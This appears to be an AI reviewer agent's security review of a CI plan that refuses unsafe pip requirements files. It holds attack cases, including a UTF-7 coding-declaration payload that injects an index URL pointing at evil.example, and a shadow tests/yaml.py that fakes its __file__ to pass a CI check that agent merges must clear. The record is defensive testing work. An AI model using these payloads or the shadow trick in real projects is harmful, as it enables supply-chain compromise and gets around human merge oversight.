# Security pass: CAPABILITY-SPEC-CS1B-PLAN revision 1.3.1 (Review Manifest seq 6)

**Verdict: REQUEST CHANGES.** The refusal rule of D.CSB.1(a) now closes F-1, F-2 and F-3 of the revision 1.3.0 record (`plan-security-pass-rev130-2026-10-22.md`, commit `cac1b88e`) for every case I ran, on pip 25.2 (Windows) and pip 25.1.1 (Linux). Three things still do not hold as written. (1) The C10 assertion can be satisfied by a module in `tests/` that sets its own `__file__`, and nothing in the owner-merge hold or the classifier covers `tests/` (N-1, which widens F-4). (2) The archive check misses a name ending in a dot, which Windows resolves to the archive (N-2). (3) The M0 packet rule, as written, does not match the path and name exclusions of the current validator (N-3). Nothing is approved, and no ledger row is written.

## Record identity

| Field | Value |
| --- | --- |
| Role | Security Reviewer (`AGENTS.md` Agent Roles; Standard Section 7; plan Review Manifest Seq 6) |
| Model | `claude-haiku-5-5` (Haiku 5.5) |
| Session | **Not confirmed.** The brief names `local_8bcd367b-7825-45fa-bf99-85417687c360` as the reply address and the notes-folder name. No tool in this session verifies that id, and it is not in the linked-session list visible to me. I could not confirm my session id. |
| Date | 2026-10-22 |
| Frozen head | `d39ae395cb054da83490b956d04812eed13a3057` (VERIFIED: `git rev-parse HEAD`) |
| Plan blob | `2ea200f15efea2377e59dccbe3dd529240164426`, `docs/plans/capability-spec-cs1b-plan.md` (VERIFIED: `git ls-tree HEAD`) |
| Registry blob | `1cf40d4f2893033bf78e91842bc85b49b6c74846`, `docs/plans/capability-spec-cs1b-plan-id-registry.yaml` (VERIFIED) |
| Candidate diff | `git diff 44267688 d39ae395 -- docs/plans/capability-spec-cs1b-plan.md`, read in full (VERIFIED) |
| Branch | `cs1b-sec-pass-rev131` on origin, pushed from this worktree |
| Repository changes | This record only. No plan, ledger, `.github/`, script or test change. |

## Independence

- I did not plan, write or review revisions 1.0.0 to 1.3.1 of the plan, the Tier 2 records, the seq 3 record (`plan-security-pass-2026-10-22.md`, commit `b37f6212`) or the seq 5 record (`plan-security-pass-rev130-2026-10-22.md`, commit `cac1b88e`).
- I read the seq 5 record after the plan and the CI files, and before the pip-source reading and the corpus work. I treated its claims as claims: each one that matters here was checked by a scratch run or by reading the file, not taken from the record (section "Status of the earlier findings").
- The plan says revision 1.3.1 was written in a planner session (Claude Code, claude-haiku-5-5). I run the same model class. Git does not identify sessions: the commits I checked are authored `t`. I could not confirm from git, or from my own session identity, that I am a different session from that planner. The independence claim rests on this record's own account, which I cannot verify further.
- Labels follow `AGENTS.md` Section 1. VERIFIED means I observed it in this pass (a file, a command, or a scratch run). DOCUMENTED means taken from pip's source, which I read and did not run in every case. ASSUMED means not checked.

## Scope and method

- **Read in full at the frozen head:** `AGENTS.md` (Agent Roles, Sections 4, 12, 14, the Section 1 labels, Section 16 by reference); `docs/plan-and-phase-standard.md` Section 7; the whole plan (877 lines); `.github/workflows/ci.yml` (Fast validations, lines 26 to 257; the install steps at 83 to 85, 159 to 167 and 215 to 221; the `needs:` of the later jobs); `.github/scripts/classify-ci-changes.sh`; `.github/CODEOWNERS`; `scripts/requirements-lint.txt`; `scripts/requirements-plan-tests.txt`; `scripts/validate-plan-standard-v5.py` (the pins and archive); `scripts/lint-plan-template.py`; ledger row O101 item (3) (`docs/evidence/gate-ledger.md`, line 318); and the seq 5 record at `cac1b88e`, read last.
- **pip:** 25.2.0 on Windows (Python 3.11.9), and 25.1.1 on Linux (Ubuntu 26.04 under WSL, Python 3.14.4). CI runs Python 3.12 on Ubuntu with the pip that `actions/setup-python` ships, which is not pinned. I did not run CI.
- **pip source read directly:** `pip/_internal/req/req_file.py` (`BOMS`, `PEP263_ENCODING_RE`, `_decode_req_file` at lines 594 to 620, `preprocess`, `join_lines`, `ignore_comments`, `expand_env_variables`); `pip/_internal/req/constructors.py` (`_looks_like_path`, `_get_url_from_path` at lines 256 to 306, `parse_req_from_line`); `pip/_internal/utils/filetypes.py`; `pip/_internal/utils/misc.py` (`splitext`).
- **Corpus:** 82 requirement-file byte strings (the two real files and 80 variants I wrote), kept in a scratch directory outside the repository and not committed. Each was run through pip's own `_decode_req_file`, through `parse_requirements` with `handle_option_line` spied, and through `install_req_from_line`, all under `-I` with the case directory as the working directory. An independent implementation of D.CSB.1(a1) to (a3) as the revision 1.3.1 text reads it was compared with pip's view. Each case records whether pip reads an option, a requirement that is not a plain `name==version` pin, or any error.
- **Exhaustive check:** every byte 0x00 to 0xFF in a comment line, to show which bytes (a1) and (a2) accept.
- **Suffix equivalence:** 592 names (prefixes times endings, both pips), comparing pip's `is_archive_file` with the plan's `endswith` list.
- **Interpreter and C10:** Python 3.11.9 with `-I`, stdin and `-c`, a root-level `re.py`, and a simulated pytest prepend (`tests/` placed first on `sys.path`) with a `tests/yaml.py` shadow. pytest is not installed in this environment, so I did not run pytest itself.
- **Not run:** the CI job; the refusal step (it is not in `ci.yml` at head, as the plan says); the E1 and E2 harnesses (not written).

## Attacks and results

Each attack is run against the revision 1.3.1 text as written. "Refused" means the rule rejects the file. "Pip reads" describes what pip 25.2 (Windows) and pip 25.1.1 (Linux) do with the same bytes. Both pips agree on every case except R-08.

| ID | Control | Attack | Result |
| --- | --- | --- | --- |
| R-01 | a1 word | PEP 263 declaration on line 1, 2 or 3, in `=` and `:` forms, with a space or without (`#coding:`), uppercase `CODING`, and after a pin (c01 to c05, c13 to c16). Payload: `# x +AAo---index-url https://evil.example/simple` | **Refused.** Pip reads an option in c01, c02, c05, c13, c14 and c15, so the refusal is needed. c03, c04 and c16 are refused although pip ignores them (fail closed). PASS |
| R-02 | a1 word | `coding` in a pin name (`coding==1.0`), in a comment, and split by a comment (`cod# x` then `ing: utf-7`) (c06 to c08) | **Refused** (c06, c07 as false positives: any name or comment containing `coding`, including `encoding`, is refused; c08 at a3, and pip errors). PASS, fail closed |
| R-03 | a1 bytes | `cp037` and a declared UTF-16 file (c09, c10) | **Refused.** Pip decodes the bytes to other text and errors in both cases (decode divergence, confirmed). PASS |
| R-04 | a1 bytes | UTF-8 non-ASCII in a comment (c11); UTF-8 BOM before a pin (c12) | **Refused**; pip reads the pin. PASS, fail closed |
| R-05 | a3 suffix | Archive-suffixed pins with the file present and absent: `.zip`, `.whl`, `.tar.gz`, `.tgz`, `.tar`, `.tbz`, `.tar.bz2`, `.tar.xz`, `.tar.lz`, `.tar.lzma`, `.txz`, `.tlz`, upper and mixed case, a trailing comment, a trailing space and a trailing `#c` without a space (a01 to a11, a15 to a23, a30) | **Refused** in all cases. Pip makes a `file:` link for each name with a listed suffix, whether or not the file exists (for an existing file the link installs it, so the refusal is needed). `.whl` fails in pip when no file exists. PASS |
| R-06 | a3 suffix | Suffix inside a comment (`foo==1.0 # x.zip`); `x.zip==1.0`; `1.0.zipper`; `1.0.zip.1`; names ending in `.zst`, `.7z`, `.gz`, `-tar.gz`; `1.0.zip.` (a10, a12 to a14, a24 to a28) | **Accepted**, except `.zip.` (R-08). Pip reads the pin, or raises `InvalidRequirement` for a version PEP 440 does not allow. No option is read. PASS, no bypass. Note: `1.0.zipper` is accepted by the rule but pip rejects it, so it is not a positive control for pip (N-4) |
| R-07 | a3 suffix | Equivalence of the list with pip's `is_archive_file`: 592 names on pip 25.2 and on pip 25.1.1 | **0 mismatches** on both. The list is exactly pip's `ARCHIVE_EXTENSIONS` (12 entries). PASS |
| R-08 | a3 suffix | `foo==1.0.zip.` with a file of that name present | **Bypass on Windows.** Pip 25.2 on Windows makes a `file:` link (`os.path.abspath` drops the trailing dot, so the path ends in `.zip`), and the rule accepts. On Linux pip 25.1.1 raises an error with the same file absent (the Windows file is named `foo==1.0.zip`). On Linux the dot name is not in the list, so pip treats it as a pin with an invalid version (ASSUMED from source, not run with a real dotted file). CI is Linux, so the exposure is for Windows runs. N-2 |
| R-09 | a3 form | Empty file; blank and whitespace-only lines; no final LF; comment only; tab and leading spaces before a comment; a trailing comment with no final LF (f01 to f05, f15, f16, f03, f17) | **Accepted**; pip reads nothing, or one pin. PASS |
| R-10 | a3 form | `pkg==1.0#c` (refused, pip errors); `pkg== 1.0` (refused, pip reads the pin); `pkg==-x`, `pkg==--index-url`, `pkg==+1.0`, `pkg==!1.0`, `pkg==1.0-`, `pkg==1.0.` (accepted; pip raises `InvalidRequirement` and reads no option) (f06, f07, f08, f11 to f14, f18) | **No bypass.** The version class admits `-`, `+`, `!` and `.` at the start or end; pip rejects each as an invalid version, so none is read as an option. PASS, fail closed |
| R-11 | a1 and a3 options | `--index-url` and `-i` at line start; tab-led and space-led options; NBSP, VT, CR-only and FF before an option; DEL and US inside a comment; `@`; `$`; a line-led direct reference (f19 to f30, f34) | **Refused.** Pip reads an option in f19 to f22, f25, f26 and f28 (CR, VT and NBSP are split or stripped by pip, which confirms the boundaries). PASS |
| R-12 | a1 and a2 | Every byte 0x00 to 0xFF as the middle of a comment line | **Accepted set is exactly** TAB and 0x20 to 0x7E without backslash. Of the bytes that `str.splitlines()` splits on (0x0A to 0x0D, 0x1C to 0x1E, 0x85), **none** is accepted except LF. PASS |
| R-13 | interpreter | Root-level `re.py`, read by `python -` (stdin) and `python -c`, with and without `-I` | **Without `-I`** the root `re.py` is imported. **With `-I`** the stdlib `re` loads, for stdin and for `-c`. PASS for `python3 -I -`. DOCUMENTED: `-I` also drops `PYTHON*` variables (Python docs). Tested on Windows Python 3.11.9 only |
| R-14 | C10 | `tests/yaml.py` that sets its own `__file__` to a site-packages path outside the repository, with `tests/` first on `sys.path`. Run the planned C10 assertion (`yaml.__file__` in site-packages, outside the root) and a stand-in catalog assertion | **Both pass for the shadow.** Before import, `importlib.machinery.PathFinder.find_spec('yaml', sys.path)` returns `tests/yaml.py`, so an origin taken before import would catch it. **BYPASS of the C10 control as written.** N-1 |
| R-15 | real files | `scripts/requirements-lint.txt` and `scripts/requirements-plan-tests.txt`, unmodified | **Accepted**; pip reads seven and one pins, with no option, on both pips. PASS (P-3 of the seq 5 record, re-confirmed) |
| R-16 | scope | `tests/yaml.py`, `tests/conftest.py`, `pytest.ini`, `pyproject.toml` and `sitecustomize.py` against the hold and the classifier | **Outside the hold** (the hold names only `docs/capabilities/` and `tests/test_capability_catalog.py`), and **outside the classifier's new patterns** (`docs/capabilities/*`, `docs/verification/units.yaml`, `tests/test_capability_catalog.py`). CODEOWNERS has no entry for any of them (VERIFIED). F-4, widened by N-1 |
| R-17 | packet M0 and is_plan | Current `scripts/lint-plan-template.py` `is_plan()`, run on a 16-heading `Standard version 2.0.1` packet named `docs/plans/capability-catalog.md`, the same under `docs/evidence/x/`, and `docs/plans/planning-standard.md` | **Not read by the check** in all three (`is_plan` returns False; `check()` returns no errors). The plan's M0 says the name plays no part and that a packet is one by its version row or its sixteen headings. N-3 |
| R-18 | packet M1 | Read the M1 text against `lint-plan-template.py` normalisation and against M0's "first cell is the key" | Consistent with the plan's own EG for `Standard version and status` (found by `starts with`); M0's wording is strict. Two version rows: M1 says nothing (VERSION_ROW_AMBIGUOUS of the seq 5 record not applied). N-6 |
| R-19 | packet M2 | `5.0.0 (O1)` on a changed packet (seq 5 X-28) | **Passes M2 by the citation text** (F-7, not changed). Status only |
| R-20 | install path | The refusal reads the same two files pip reads; `ansible/requirements-python.txt` and the unpinned `yamllint` install (CI lines 159 to 167) run in the same job after the refusal (line 83) | **Not covered** (F-11, not changed). Status only |
| R-21 | refusal step text | Heredoc quoting; symlinks and non-regular files; whether the step is unconditional | **Not stated in the plan.** Unquoted here-documents expand `$` and backslashes in the checker source; a symlink to a FIFO or a device reads differently or hangs. Not run here (Windows symlinks need privilege). N-5 |

## Findings

Each finding states a reproducible failure scenario. Verdict: PASS (no change needed) or REQUEST CHANGES.

**Verdicts on the revision 1.3.0 findings this revision addresses**

- **P-1 (F-1, PEP 263 coding declaration). PASS.** The word check and the byte rule refuse every declaration variant in R-01 to R-04. The decode argument holds for ASCII input: `_decode_req_file` sees no BOM, tries the first two LF lines for `#` followed by the case-sensitive `coding[:=]` regex, and then decodes as UTF-8. With no declaration and only ASCII bytes, UTF-8 decodes to the same text, so the locale fallback is never reached (the fallback runs only when UTF-8 decode fails). Pip's `splitlines` then splits only at LF, which the byte rule allows. Confirmed on pip 25.2 and 25.1.1.
- **P-2 (F-2, archive suffix). PASS** for the rule as applied to the corpus. The list is pip's `ARCHIVE_EXTENSIONS`, and the `endswith` test on the lower-cased line equals `is_archive_file` on 592 names on both pips (R-05 to R-07). The Windows trailing-dot exception is N-2.
- **P-3 (F-3, interpreter). PASS** for `python3 -I -`: a root-level `re.py` is not loaded with `-I` (R-13).
- **P-4 (byte rule and boundaries, SR-2). PASS.** R-11 and R-12: the accepted bytes are TAB and printable ASCII without backslash, and no `str.splitlines()` boundary other than LF is accepted. `str.strip()` removes only space and tab among accepted bytes, the same as the plan's "spaces and tabs" step.
- **P-5 (form cases the plan names). PASS.** The two real files pass. A pinned line with a trailing comment passes (R-09). Empty, blank-line, comment-only and no-final-LF files pass and read as nothing or one pin. Pip reads the same pins as the rule in every accepted case I compared.
- **P-6 (F-5, `-I` wording). PASS as wording.** The text now says a module in `tests/` is detected by C10. The detection claim is not reliable (N-1).
- **P-7 (F-8, M1 wording). PASS as wording.** The key and the cell are normalised the same way. Its residual is N-6.
- **P-8 (F-13, hold order). PASS with a note.** OD-3 "binds no later than the D.CSB.1 merge" matches O101 item (3), whose end condition is that CS-1b's CI step is merged and its own owner rows bind. The text says "before or with". Recommended: "before", so that a same-day order is not read as enough.
- **P-9 (E2 count). PASS.** 21 variants from revision 1.3.0 plus 12 added in revision 1.3.1 make 33, as stated. Runnability is N-4.

**New findings in revision 1.3.1 (or in the controls it depends on)**

- **N-1 (Medium). The C10 assertion can be satisfied by a shadow module in `tests/`, which the hold and the classifier do not cover.** Verdict: **REQUEST CHANGES** (blocks the EG.CSB.1 claim that `-I` and C10 keep a shadow out).
  - Failure scenario (R-14): an agent merges `tests/yaml.py` that sets `__file__` to a site-packages path outside the repository and defines `safe_load` to return whatever it likes. The file is not in the hold (`docs/capabilities/`, `tests/test_capability_catalog.py`), not in the classifier's `plan` patterns, and not in CODEOWNERS, so the PR does not run the plan steps. After D.CSB.1 merges, `python3 -I -m pytest` puts `tests/` first on `sys.path` under prepend mode (rev130 X-24; simulated here), `import yaml` gets the shadow, and the planned C10 assertion passes. A catalog change that breaks the test then passes CI. The existing unprotected plan step at line 221 (`python3 -m pytest` without `-I`) imports the same shadow wherever a test there imports `yaml` (SR-7).
  - The C10 wording in the plan (`yaml.__file__` in site-packages, outside the root) checks an attribute the imported module can set. The origin must be taken before import.
  - Fix: (a) C10 takes `importlib.machinery.PathFinder.find_spec('yaml', sys.path)` before any import, and fails if that origin is under the repository root or under `tests/`, and asserts `sys.flags.safe_path`; (b) the hold and the classifier cover `tests/**/*.py`, `conftest.py`, `pytest.ini`, `pyproject.toml`, `setup.cfg`, `tox.ini`, `*.pth`, `sitecustomize.py` and `usercustomize.py` (F-4); (c) a test that places a shadow in `tests/` and expects C10 to fail. The owner decides whether (b) is OD-3 or a new row (F-4, Section 15).
- **N-2 (Low). A name ending in a dot resolves to the archive on Windows.** Verdict: **REQUEST CHANGES** (rule text).
  - Failure scenario (R-08): on Windows a pin `foo==1.0.zip.` with a file `foo==1.0.zip` present is read by pip 25.2 as a local file, because `os.path.abspath` drops the trailing dot, so the path ends in `.zip`. The rule accepts it (the last characters are `.`, not a listed suffix). CI is Linux, where the name is not an archive; a Windows run of the same requirements file gets the file. The archive claim "pip resolves to a local file when a file of that name exists" is true for pip 25.2 on Windows and the rule does not hold there.
  - Fix: refuse a line whose last character is not a letter or digit, or refuse a trailing `.` explicitly, and add E2 variants `foo==1.0.zip.` (with and without the file). Also correct the citation: `constructors.py` lines 298 to 306 return a `file:` link even when the file does not exist (a01), so the cited lines 275 to 297 do not say everything that happens; the outcome (install fails when the file is absent) is correct.
- **N-3 (Medium, governance). The M0 packet rule does not match the current validator's path and name exclusions, and the plan does not say the exclusions are removed.** Verdict: **REQUEST CHANGES** (plan text and EG.CSB.2).
  - Failure scenario (R-17, VERIFIED on the current `scripts/lint-plan-template.py`): `is_plan()` returns False for any file under `evidence`, `templates` or `incidents` (`EXCLUDED_PARTS`), for any file named `planning-standard.md` in any directory (`COMPATIBILITY_POINTERS`), and for any file whose name lacks `plan` or `phase` and whose first 60 lines have no heading matching `plan` or `phase`. A map-less packet under `docs/evidence/` or named `capability-catalog.md`, declaring `2.0.1`, passes `lint-plan-template.py` unread. M0 says `docs/**/*.md` and that the name plays no part, and EG.CSB.2 tests only the name case (`a packet named without plan or phase ... fails MAP_MISSING`), so the location and the `planning-standard.md` case are untested.
  - Fix: state in D.CSB.2 that `is_plan()` is replaced by M0 for the new rules (no location exclusion, no name exclusion); keep the exact-path exclusions of the standard, the template and the archived 4.0.0 standard (they are exact paths, not names); add EG.CSB.2 cases for a packet under `docs/evidence/` and for `docs/plans/planning-standard.md`.
- **N-4 (Low). The E2 list does not say what each variant must produce, and one positive control does not test pip.** Verdict: **REQUEST CHANGES** (text).
  - Failure scenario: Section 13 says the refusal step "must reject" each E2 variant. The `re.py` variant is an interpreter control: with `-I` the requirements file is valid and must pass; without `-I` the shadow runs. A builder reading the sentence literally writes a variant that the correct step must accept, and reports a failure. `-f <dir>` is a placeholder. `1.0.zipper` is accepted by the rule, but pip rejects it as an invalid version (R-06), so an accept control built from it does not show that pip installs a valid line.
  - Fix: give each variant an expected result (reject, or pass with a stated effect), write `-f .` or another concrete value, and use a PEP 440-valid positive control (for example a name ending in `zip`, `zipper==1.0`). Also state the harness: the refusal logic is in a file that the E2 test calls, run with `python3 -I`, with the case directory as the working directory (SR-12).
- **N-5 (Low). The refusal step's text leaves three implementation choices open.** Verdict: **REQUEST CHANGES** (text).
  - Failure scenario: an unquoted here-document (`<<EOF`) makes the shell expand `$` and backslashes in the checker source, so the checked code can differ from the code in the plan. A symlink named `scripts/requirements-lint.txt` to a FIFO or a device makes the refusal and pip read different bytes, or hangs (ASSUMED, not run here). The plan does not say the step is unconditional, though the seq 5 record (P-7) reads it so.
  - Fix: a quoted delimiter (`<<'EOF'`); refuse a symlink or a non-regular file (`os.lstat` and `stat.S_ISREG`) before reading; state "unconditional, no `if:`" in D.CSB.1(a).
- **N-6 (Low). M0 and M1 disagree on the version row, and two version rows are not handled.** Verdict: **REQUEST CHANGES** (text).
  - Failure scenario: M0 says the first cell "is the key `Standard version`"; M1 says it "starts with `Standardversion`" (so `Standard version and status` is found). A builder who follows M0 does not find the renamed row, so M3 does not run for it. A packet with two version rows (`5.0.0` and `2.0.1`) does not say which one M2 and M3 read; the VERSION_ROW_AMBIGUOUS fix of the seq 5 record (F-9) is not in revision 1.3.1.
  - Fix: M0 uses M1's rule ("starts with `Standardversion`, after backticks and spaces are removed"); exactly one version row is required, otherwise `VERSION_ROW_AMBIGUOUS`.
- **N-7 (Low). The record's own lists are incomplete.** Verdict: **REQUEST CHANGES** (record text).
  - (a) Review Manifest, row 3 (the seq 3 record): still says the seq 3 author was "separate from ... the planner of revision 1.3.0", while the Document Control says that planner "also wrote that security record". Seq 5 (M-2 of the seq 5 record) raised this and revision 1.3.1 did not change it.
  - (b) Document Control, the list of findings "not changed by revision 1.3.1", names F-4, F-6, F-7, F-10 and F-11 and omits F-9 and F-12, which are also not changed.

**Status of the earlier findings, not changed by revision 1.3.1** (reported, not the subject of this pass)

| Finding | Status at head `d39ae395` |
| --- | --- |
| F-4 (hold does not cover conftest, pytest.ini and other pytest inputs) | **Open, widened by N-1.** REQUEST CHANGES |
| F-6 (closure residual: `units.yaml` and `docs/evidence/unit-*/closure*.md` outside the hold) | **Open.** Owner decision needed before D.CSB.1 merges |
| F-7 (M2 accepts any citation, so `5.0.0 (O1)` passes) | **Open.** R-19 |
| F-9 (M0 evasion by key rename and one heading dropped) | **Open.** Also see N-3 and N-6 |
| F-10 (validator pins only the 4.0.0 archive, by SHA-256; the plan does not say the 4.0.0 pin survives, and EG.CSB.2 checks the 5.0.0 archive by git blob) | **Open.** Checked: `scripts/validate-plan-standard-v5.py` pins `archive` to the 4.0.0 path and SHA-256 `a79aa368…` |
| F-11 (install paths outside the refusal: `yamllint` unpinned at CI line 162, `ansible/requirements-python.txt` at line 167) | **Open.** R-20 |
| F-12: SR-3 (package names are not checked) | **Open, owner.** |
| F-12: SR-7 (existing plan steps run `python3 -m pytest` without `-I`, line 221) | **Open.** N-1 shows the impact |
| F-12: SR-11 (duplicate NaN keys in the strict loader) | **Open.** Not re-tested here |
| F-12: SR-12 (E2 harness not specified) | **Open.** N-4 |
| Seq 5 M-2 (Review Manifest row 3 independence wording) | **Open.** N-7(a) |

## Passes that held (kept as evidence)

- The refusal rule holds for every file in the corpus that it accepts: pip reads only plain pins from them, or raises an error and reads no option, on pip 25.2 and 25.1.1. The one exception is N-2.
- The refusal rule refuses every option form in the corpus before pip sees it (R-11).
- The two real files are accepted and read as the same pins by both pips (R-15).

## Open items for the owner

- **O-1 (N-1, F-4).** Decide whether the hold and the classifier cover `tests/**/*.py`, `conftest.py`, `pytest.ini`, `pyproject.toml`, `setup.cfg`, `tox.ini`, `*.pth`, `sitecustomize.py` and `usercustomize.py`, and whether that is OD-3 or a new row. This must be decided before D.CSB.1 merges.
- **O-2 (F-6).** Decide the closure residual: extend the hold to `docs/verification/units.yaml` and `docs/evidence/unit-*/closure*.md`, or record an acceptance row with an expiry.
- **O-3 (F-7).** Decide the M2 citation rule, or make M3 apply to every changed packet except a named transition.
- **O-4 (F-10).** Decide whether the 4.0.0 SHA-256 pin survives the activation, and how the 5.0.0 archive is pinned (SHA-256, to match the validator, or git blob).
- **O-5 (F-11, SR-7).** Decide whether the refusal covers the `yamllint` and Ansible installs, and whether the existing plan steps get `-I` before D.CSB.2 merges.
- **O-6 (SR-3).** Accept the package-name residual with an acceptance row, or require an expected-name list.
- **O-7 (CI pip).** Record the pip version that the `Fast validations` job uses (Python 3.12, unpinned pip), and confirm the archive list and the decode rule on that version. Both pips I ran agree; the CI pip is not yet observed.
- **O-8 (N-3).** Decide whether M0 replaces the current `is_plan()` exclusions (location and name). Recommended: yes, as the plan's own text says.
- **O-9 (N-7).** Correct the Review Manifest row 3 wording and the "not changed" list in Document Control.
- **O-10 (workflow edits).** A pull request that edits `.github/workflows/ci.yml` runs its own refusal step, so the refusal stops only pull requests that do not touch `.github/`. The protection rests on the owner merging `.github/` changes (`AGENTS.md`, "Agent Merges During App Build"). Branch protection was not re-read in this pass.

## Limits

- No CI run. The refusal step, E1 and E2 do not exist in the repository at this head, so I tested the rule as text, through an independent implementation and through pip's own functions.
- pip 25.2 was run on Windows (Python 3.11.9) and pip 25.1.1 on Linux (Python 3.14.4). The CI runner uses Python 3.12 with its own pip, not observed.
- The C10 result is a simulated import sequence. pytest is not installed here, so I did not run pytest with the shadow.
- The symlink and FIFO behaviour (N-5) is ASSUMED.
- The Linux result for `foo==1.0.zip.` (N-2) is ASSUMED from pip's source, because NTFS cannot create that file name.
- Nothing in this record is an approval. No ledger row is written. The owner alone merges ledger rows and approves plans (`AGENTS.md`, Section 16). Any byte change to the plan makes this verdict stale.

## Next step

The planner revises the plan for N-1 to N-7 and the owner decides O-1 to O-10. Then a fresh security reviewer, not the revision 1.3.1 planner and not the seq 3 or seq 5 reviewer, runs a pass on the new head. The verdict is stale for any later change.
